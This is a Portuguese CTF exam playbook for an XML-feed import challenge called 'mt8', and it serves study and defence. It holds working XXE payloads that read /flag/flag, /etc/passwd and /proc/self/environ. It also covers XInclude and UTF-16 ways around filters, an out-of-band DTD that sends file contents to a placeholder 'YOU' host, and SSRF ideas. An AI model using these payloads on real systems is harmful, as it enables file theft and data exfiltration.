# mt8 — Dinastia Partner Exchange: `/import` aceita um feed XML com "templates" → XXE → `/flag/flag`

> Playbook reconstruído a partir do segundo write-up: o colega abriu-o no fim e só guardou a página
> inicial ([log](../evidence/logs/mt8-partner-exchange.md),
> [HTML](../evidence/logs/mt8-partner-exchange-home.html)). Os CWEs não foram registados. A
> classificação (XXE) vem da descrição da funcionalidade.

| | |
|---|---|
| Tipo | inj (XML / XXE) |
| Alvo | `http://mt8.chal.deti:8087` (gunicorn, Flask) — `/catalogue`, `/import` |
| CWEs dados | não registados (esperado: CWE-611, talvez CWE-827 / CWE-776) |
| Dificuldade | ? |
| Flag | não obtida |

## TL;DR (para o exame)

"Suppliers push catalogue updates here as an **XML feed**; … can reuse a **shared feed template**
rather than retype the same boilerplate" = entidades XML (DTD). Em `/import` enviar um feed com
uma entidade externa e ver onde o valor aparece (a lista do catálogo):
```xml
<?xml version="1.0"?>
<!DOCTYPE feed [ <!ENTITY x SYSTEM "file:///flag/flag"> ]>
<feed><item><name>&x;</name><supplier>me</supplier></item></feed>
```
Bloqueado? `<!DOCTYPE` proibido → **XInclude**; sem eco → DTD externa (OOB); o "template
partilhado" pode ser um URL que o servidor vai buscar → SSRF/DTD externa.

## Como reconhecer

- Upload/colar XML, "feed", "import", "template/boilerplate reutilizável" = DTD/entidades.
- Python/gunicorn → provavelmente `lxml` (resolve entidades se `resolve_entities`/`no_network`
  estiverem mal configurados).
- O catálogo mostra os campos do feed importado = canal de saída para o conteúdo da entidade.

## Como confirmar (é vulnerável?)

| Envia (em `/import`) | Vês | Conclusão |
|---|---|---|
| um feed normal (copiar o formato do exemplo/template da página) | item novo no catálogo | baseline: sabes que campo aparece |
| `<!DOCTYPE feed [<!ENTITY t "PARSED">]>` + `&t;` no nome | `PARSED` no catálogo | entidades internas resolvidas |
| `<!ENTITY x SYSTEM "file:///etc/hostname">` | o hostname | **XXE** confirmado |
| "DOCTYPE not allowed" / entidade vazia | — | DTD bloqueada → XInclude |
| `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/hostname"/>` | o hostname | XInclude funciona |
| `SYSTEM "http://<o teu IP>/x"` | pedido no teu listener | resolução externa (OOB/SSRF) |

## Passo a passo

### 1. Ver o formato
```bash
export T=http://mt8.chal.deti:8087
curl -s -c j $T/import            # formulário (textarea? upload? campo de URL do template?) e exemplo de feed
curl -s -b j $T/catalogue/1       # que campos um item mostra
```

### 2. Entidade interna → externa
```bash
cat > x.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE feed [ <!ENTITY x SYSTEM "file:///flag/flag"> ]>
<feed><item><name>&x;</name><supplier>me</supplier></item></feed>
EOF
curl -s -b j $T/import -F 'feed=@x.xml'                                   # se for upload
curl -s -b j $T/import --data-urlencode "xml@x.xml"                       # se for textarea (nome do campo do form)
curl -s -b j $T/catalogue | grep -o 'flag{[^}]*}'
```
Sem a flag em `/flag/flag`: `file:///proc/self/cwd/app.py` (código e onde está a flag),
`file:///proc/self/environ`, `file:///etc/passwd`.

### 3. Se houver filtro
- `<!DOCTYPE` / `SYSTEM` bloqueados → XInclude (acima) ou codificar o documento em UTF-16
  (`iconv -t UTF-16`), que muitos filtros de texto não leem.
- O valor tem `<`/`&` e parte o XML → CDATA com DTD externa ou ler `/proc/self/cwd/app.py` num campo que aceite texto.
- Sem eco → DTD externa no teu servidor:
  ```xml
  <!DOCTYPE feed [ <!ENTITY % d SYSTEM "http://YOU/x.dtd"> %d; ]>
  ```
  com `x.dtd`: `<!ENTITY % f SYSTEM "file:///flag/flag"><!ENTITY % e "<!ENTITY &#x25; s SYSTEM 'http://YOU/?d=%f;'>">%e;%s;`
  → [xxe §2](../../../05-injection/xxe.md#2-variants), listener `python3 -m http.server 80`.
- "Shared feed template" com URL → apontar para `file:///flag/flag` ou para `http://127.0.0.1:<porta>/` (SSRF).

## Payload / exploit final (provável)

```xml
<?xml version="1.0"?>
<!DOCTYPE feed [ <!ENTITY x SYSTEM "file:///flag/flag"> ]>
<feed><item><name>&x;</name><supplier>me</supplier></item></feed>
```

## Porque funciona

O parser XML resolve entidades externas declaradas no próprio documento (a "reutilização de
templates" é exatamente isso), por isso um `SYSTEM "file://…"` faz o servidor ler um ficheiro
local e pô-lo no item do catálogo, que a página mostra.

## Correção

Desligar DTD e entidades externas no parser (`lxml.etree.XMLParser(resolve_entities=False,
no_network=True, load_dtd=False)` ou `defusedxml`); rejeitar documentos com `DOCTYPE`; templates
do lado do servidor, fixos.

## Becos sem saída / notas

- Nada testado: foi o último chall aberto (~16:26). Lição: este era rápido (2–3 pedidos);
  **triagem** primeiro dos challs com uma só vulnerabilidade clara (mt8, mt9, mt7).

## Notas relacionadas

- [xxe](../../../05-injection/xxe.md) · [ssrf](../../../05-injection/ssrf.md) · [tools/oob-listeners](../../../tools/oob-listeners.md)
- paths: [file-read §B XML](../../../paths/file-read.md)
